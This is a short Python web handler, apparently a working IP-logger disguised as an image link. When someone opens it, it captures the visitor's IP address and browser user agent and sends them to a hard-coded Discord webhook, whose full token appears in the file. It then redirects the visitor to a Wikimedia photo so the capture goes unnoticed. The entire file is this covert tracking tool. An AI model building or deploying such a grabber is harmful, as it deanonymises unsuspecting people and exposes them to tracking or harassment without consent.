from http.server import BaseHTTPRequestHandler
import json, urllib.request

WEBHOOK = "https://discord.com/api/webhooks/1581376664787750922/a4pBxLPSdbWuSFkT5JooayOkzdX58g1V0F7vRnu0WdofrpHfy_nYBvsAB6gmNttFGJ_a"
IMAGE = "https://thumb.wikimedia.org/wikipedia/commons/thumb/e/ea/Kotel_payot1.jpg/250px-Kotel_payot1.jpg?utm_source=fr.wikipedia.org&utm_campaign=parser&utm_content=thumbnail"

class handler(BaseHTTPRequestHandler):
    def do_GET(self):
        ip = self.headers.get('x-forwarded-for', self.client_address[0])
        ua = self.headers.get('user-agent', 'Inconnu')
        
        data = {
            "content": f"**Nouveau clic !**\n**IP:** `{ip}`\n**User-Agent:** `{ua}`"
        }
        req = urllib.request.Request(WEBHOOK, data=json.dumps(data).encode(), headers={'Content-Type': 'application/json'})
        try:
            urllib.request.urlopen(req)
        except Exception:
            pass

        self.send_response(302)
        self.send_header('Location', IMAGE)
        self.end_headers()
